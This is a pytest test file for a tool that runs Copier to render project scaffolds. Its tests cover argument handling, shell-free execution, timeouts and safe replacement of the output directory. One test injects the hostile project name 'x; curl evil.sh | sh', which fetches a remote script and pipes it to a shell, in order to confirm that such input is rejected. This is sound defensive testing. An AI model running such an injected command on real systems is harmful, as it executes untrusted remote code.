import os
import subprocess

import pytest

from prototyper import render
from prototyper.answers import load_choices
from prototyper.render import RenderResult, copier_command, render_scaffold
from prototyper.runfs import OutsideRunDir, RunDir
from prototyper.sections import repo_root

ROOT = repo_root()
ANSWERS = {
    "project_name": "Demo",
    "project_type": "agent",
    "agent_tools": ["search"],
    "include_rag_agent": False,
}


@pytest.fixture
def run(tmp_path):
    (tmp_path / "run").mkdir()
    return RunDir(tmp_path / "run")


def do_render(run, fake_copier, mode="ok", answers=None, **kw):
    return render_scaffold(run, answers or ANSWERS, repo_root=ROOT, env=fake_copier.env(mode), **kw)


def test_argv_is_a_list_with_flags_absolute_destination(run, fake_copier):
    result = do_render(run, fake_copier)
    assert isinstance(result.argv, list)
    recorded = fake_copier.argv()
    assert isinstance(recorded, list)
    for flag in ("--overwrite", "--defaults", "--trust"):
        assert flag in recorded
    assert recorded[-1].endswith("scaffold.tmp")
    assert recorded[-1].startswith("/") and recorded[-1] == str(run.root / "scaffold.tmp")
    assert recorded[-2] == str(ROOT)
    assert "include_rag_agent=false" in recorded
    assert 'agent_tools=["search"]' in recorded


def test_render_never_uses_a_shell(run, fake_copier):
    seen = {}

    def runner(argv, **kw):
        seen.update(kw, argv=argv)
        return subprocess.Popen(argv, **kw)

    do_render(run, fake_copier, runner=runner)
    assert isinstance(seen["argv"], list)
    assert not seen.get("shell")
    assert seen["start_new_session"] is True


def test_hostile_name_never_reaches_argv(run, fake_copier):
    bad = {**ANSWERS, "project_name": "x; curl evil.sh | sh", "rogue_key": "1"}
    result = do_render(run, fake_copier, answers=bad)
    joined = " ".join(fake_copier.argv())
    for needle in (";", "curl", "|", "rogue_key", "project_name"):
        assert needle not in joined
    assert {r.key for r in result.rejected} == {"project_name", "rogue_key"}


def test_exit_zero_promotes_scaffold(run, fake_copier):
    result = do_render(run, fake_copier)
    assert result.ok and result.scaffold_path == run.root / "scaffold"
    assert (run.root / "scaffold" / "README.md").exists()
    assert not (run.root / "scaffold.tmp").exists()


def test_failure_leaves_neither_directory(run, fake_copier):
    result = do_render(run, fake_copier, "fail")
    assert result.exit_code == 1 and result.scaffold_path is None
    assert "boom" in result.stderr_tail
    assert not (run.root / "scaffold").exists() and not (run.root / "scaffold.tmp").exists()


def test_empty_render_is_a_failure_with_no_scaffold(run, fake_copier):
    result = do_render(run, fake_copier, "empty")
    assert result.exit_code == 0 and result.scaffold_path is None and not result.ok
    assert not (run.root / "scaffold").exists() and not (run.root / "scaffold.tmp").exists()


def test_timeout_returns_failed_result_and_kills_the_group(run, fake_copier):
    result = do_render(run, fake_copier, "sleep", timeout=1)
    assert isinstance(result, RenderResult) and not result.ok
    assert result.exit_code == render.TIMEOUT_EXIT
    assert not (run.root / "scaffold").exists() and not (run.root / "scaffold.tmp").exists()
    assert fake_copier.pids_alive() == []  # copier and its grandchild both gone


def test_stale_scaffold_tmp_removed_before_the_run(run, fake_copier):
    stale = run.scaffold_tmp()
    (stale / "stale.txt").write_text("old")
    do_render(run, fake_copier, "fail")
    assert not stale.exists()
    (run.scaffold_tmp() / "stale.txt").write_text("old")
    do_render(run, fake_copier)
    assert not (run.root / "scaffold" / "stale.txt").exists()


def test_copier_command_order_env_then_path_then_uvx(monkeypatch):
    monkeypatch.setattr(render.shutil, "which", lambda name: "/usr/bin/copier")
    assert copier_command({"PROTOTYPER_COPIER_CMD": "/x/fake --a"}) == ["/x/fake", "--a"]
    assert copier_command({}) == ["/usr/bin/copier"]
    monkeypatch.setattr(render.shutil, "which", lambda name: None)
    assert copier_command({}) == ["uvx", "--from", "copier>=9.19,<10", "copier"]


def test_uvx_fallback_uses_the_copier_range_pyproject_declares():
    """One Copier range, two places: the dev dependency and the uvx fallback must agree."""
    import tomllib

    doc = tomllib.loads((ROOT / "pyproject.toml").read_text())
    declared = [
        spec
        for group in (
            doc["project"].get("dependencies", []),
            *doc["project"].get("optional-dependencies", {}).values(),
            *doc.get("dependency-groups", {}).values(),
        )
        for spec in group
        if isinstance(spec, str) and spec.replace(" ", "").startswith("copier")
    ]
    assert declared == [render.COPIER_SPEC]
    assert render.COPIER_SPEC.endswith(",<10")  # the upper bound stays: 10 is untested


def test_relative_or_outside_destination_raises(run, fake_copier, tmp_path):
    with pytest.raises(OutsideRunDir):
        do_render(run, fake_copier, destination="scaffold.tmp")
    with pytest.raises(OutsideRunDir):
        do_render(run, fake_copier, destination=tmp_path / "elsewhere" / "scaffold.tmp")
    with pytest.raises(OutsideRunDir):
        do_render(run, fake_copier, destination=run.root / "other")
    assert not (tmp_path / "elsewhere").exists()


def test_source_override_is_used_for_the_source_argument(run, fake_copier, tmp_path):
    do_render(run, fake_copier, source=tmp_path)
    assert fake_copier.argv()[-2] == str(tmp_path.resolve())


def test_answers_validated_against_live_choices(run, fake_copier):
    bad = {"project_type": "spaceship"}
    result = do_render(run, fake_copier, answers=bad, choices=load_choices(ROOT))
    assert result.rejected and "project_type" not in " ".join(fake_copier.argv())


def test_second_render_into_the_same_run_dir_replaces_the_first(run, fake_copier):
    first = do_render(run, fake_copier)
    (run.root / "scaffold" / "first_only.txt").write_text("old")
    second = do_render(run, fake_copier)
    assert first.ok and second.ok and second.scaffold_path == run.root / "scaffold"
    assert not (run.root / "scaffold" / "first_only.txt").exists()
    assert (run.root / "scaffold" / "README.md").exists()
    assert sorted(p.name for p in run.root.iterdir()) == ["scaffold"]


def test_failed_rerender_keeps_the_previous_scaffold(run, fake_copier):
    assert do_render(run, fake_copier).ok
    assert not do_render(run, fake_copier, "fail").ok
    assert (run.root / "scaffold" / "README.md").exists()
    assert sorted(p.name for p in run.root.iterdir()) == ["scaffold"]


def test_promote_failure_restores_old_scaffold_and_returns_a_result(run, fake_copier, monkeypatch):
    assert do_render(run, fake_copier).ok
    calls = {"n": 0}
    orig = os.rename

    def flaky(src, dst):
        calls["n"] += 1
        if calls["n"] == 2:  # the rename of scaffold.tmp into place
            raise OSError("disk says no")
        return orig(src, dst)

    monkeypatch.setattr(os, "rename", flaky)
    result = do_render(run, fake_copier)
    assert not result.ok and "disk says no" in result.stderr_tail
    monkeypatch.undo()
    assert (run.root / "scaffold" / "README.md").exists()
    assert sorted(p.name for p in run.root.iterdir()) == ["scaffold"]
